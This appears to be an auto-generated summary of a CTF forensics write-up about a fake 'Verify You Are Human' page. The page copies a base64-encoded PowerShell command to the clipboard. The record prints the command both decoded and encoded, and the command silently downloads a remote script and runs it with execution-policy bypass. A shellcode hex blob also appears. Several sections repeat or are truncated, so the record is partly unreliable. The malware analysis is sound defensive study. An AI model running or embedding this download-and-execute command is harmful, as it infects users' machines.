# Returned Hex: 5589e581ec800000006893d884846890c3c69768c39093926890c4c3c7689c939c9368c09cc6c66897c69c936894c79dc168dec1969168c3c9c4c2b90a00000089e78137a5a5a5a583c7044975f4c644242600

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CD0D0041BD1C8BC6`
> Repository: JoeLipinski/CTF-Writeups
> Original path: markdown/Huntress '25/Day 1/🐞 Verify You Are Human.md
> Source: https://github.com/JoeLipinski/CTF-Writeups/blob/5252d88d73c4d69499573bae113eeee6ccca2699/markdown/Huntress%20'25/Day%201/🐞%20Verify%20You%20Are%20Human.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `malware_analysis`
**Platform:** Unknown
**Difficulty:** 

## Description

1. Case Overview 2. Setup 3. Evidence Inventory & Chain of Custody 4. Malware Analysis 5. Indicators of Compromise (IOCs)) 6. ATT&CK Mapping 7. Findings & Flags 8. Remediation & Recommendations 9. Lessons Learned

## Concept

1. Case Overview 2. Setup 3. Evidence Inventory & Chain of Custody 4. Malware Analysis 5. Indicators of Compromise (IOCs)) 6. ATT&CK Mapping 7. Findings & Flags 8. Remediation & Recommendations 9. Lessons Learned

## Objective

Reproduce the documented solution for Returned Hex: 5589e581ec800000006893d884846890c3c69768c39093926890c4c3c7689c939c9368c09cc6c66897c69c936894c79dc168dec1969168c3c9c4c2b90a00000089e78137a5a5a5a583c7044975f4c644242600c6857fffffff0089e68d7d80b9260000008a06880746474975f7c607008d3c24b940000000b0018807474975fac9c3 and recover the flag.

## Prerequisites

- Operating System: MacOS Tools Used: #browser, #VSCode, #Gemini Network Configuration: None

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Static Analysis
- Static Analysis (command 2)
- Static Analysis (command 3)

## Tools

python, file

## Phases

### analysis: Static Analysis

E01 was obtained from https://c35b74dc.proxy.coursestack.com, which contained a unsecuredCopyToClipboard() function with a base64 value: When decoded, the stored value is: "C:\WINDOWS\system32\WindowsPowerShell\v1.0\PowerShell.exe" -Wi HI -nop -c "$UkvqRHtIr=$env:LocalAppData+'\'+(Get-Random -Minimum 5482 -Maximum 86245)+'.PS1';irm 'http://c35b74dc.proxy.coursestack.com:443/?tic=1'> $UkvqRHtIr;powershell -Wi HI -ep bypass -f $UkvqRHtIr" $HMGDSHGSHSHS = [guid]::NewGuid(); $OIEOPTRJGS = $env:Local

```javascript
unsecuredCopyToClipboard(decodeURIComponent(escape(atob("IkM6XFdJTkRPV1Ncc3lzdGVtMzJcV2luZG93c1Bvd2VyU2hlbGxcdjEuMFxQb3dlclNoZWxsLmV4ZSIgLVdpIEhJIC1ub3AgLWMgIiRVa3ZxUkh0SXI9JGVudjpMb2NhbEFwcERhdGErJ1wnKyhHZXQtUmFuZG9tIC1NaW5pbXVtIDU0ODIgLU1heGltdW0gODYyNDUpKycuUFMxJztpcm0gJ2h0dHA6Ly9jMzViNzRkYy5wcm94eS5jb3Vyc2VzdGFjay5jb206NDQzLz90aWM9MSc+ICRVa3ZxUkh0SXI7cG93ZXJzaGVsbCAtV2kgSEkgLWVwIGJ5cGFzcyAtZiAkVWt2cVJIdElyIg=="))));
```

**Expected:** Upon decoding the base64 data, the following code is found:
...
Upon executing the xor_decrypt python function in `output.py` (E04) file, a bytearray is returned:
...
Converting the code to hex using the code below, the hex value is returned

### analysis: Static Analysis (command 2)

E01 was obtained from https://c35b74dc.proxy.coursestack.com, which contained a unsecuredCopyToClipboard() function with a base64 value: When decoded, the stored value is: "C:\WINDOWS\system32\WindowsPowerShell\v1.0\PowerShell.exe" -Wi HI -nop -c "$UkvqRHtIr=$env:LocalAppData+'\'+(Get-Random -Minimum 5482 -Maximum 86245)+'.PS1';irm 'http://c35b74dc.proxy.coursestack.com:443/?tic=1'> $UkvqRHtIr;powershell -Wi HI -ep bypass -f $UkvqRHtIr" $HMGDSHGSHSHS = [guid]::NewGuid(); $OIEOPTRJGS = $env:Local

Documented artifact:
Upon visiting `http://c35b74dc.proxy.coursestack.com:443/?tic=1`, the following txt file (E02) is returned:

**Expected:** Upon decoding the base64 data, the following code is found:
...
Upon executing the xor_decrypt python function in `output.py` (E04) file, a bytearray is returned:
...
Converting the code to hex using the code below, the hex value is returned

### analysis: Static Analysis (command 3)

E01 was obtained from https://c35b74dc.proxy.coursestack.com, which contained a unsecuredCopyToClipboard() function with a base64 value: When decoded, the stored value is: "C:\WINDOWS\system32\WindowsPowerShell\v1.0\PowerShell.exe" -Wi HI -nop -c "$UkvqRHtIr=$env:LocalAppData+'\'+(Get-Random -Minimum 5482 -Maximum 86245)+'.PS1';irm 'http://c35b74dc.proxy.coursestack.com:443/?tic=1'> $UkvqRHtIr;powershell -Wi HI -ep bypass -f $UkvqRHtIr" $HMGDSHGSHSHS = [guid]::NewGuid(); $OIEOPTRJGS = $env:Local

Documented artifact:
Upon visiting `http://c35b74dc.proxy.coursestack.com:443/?tic=2`, a blank PDF is returned. According to the above text file, (E02) the PDF is actually a zip file. Converting the PDF to a Zip and decompressing it, results in a folder containing python compiled files (.pyc), python executables, windows .dll files, sub-folders and one python source file (`output.py`). Upon examining the `output.py` file (E04), the following source code is found:

**Expected:** Upon decoding the base64 data, the following code is found:
...
Upon executing the xor_decrypt python function in `output.py` (E04) file, a bytearray is returned:
...
Converting the code to hex using the code below, the hex value is returned

## Source

- Repository: `JoeLipinski/CTF-Writeups`
- Path: `markdown/Huntress '25/Day 1/🐞 Verify You Are Human.md`
- Commit: `5252d88d73c4d69499573bae113eeee6ccca2699`
- URL: https://github.com/JoeLipinski/CTF-Writeups/blob/5252d88d73c4d69499573bae113eeee6ccca2699/markdown/Huntress%20'25/Day%201/🐞%20Verify%20You%20Are%20Human.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
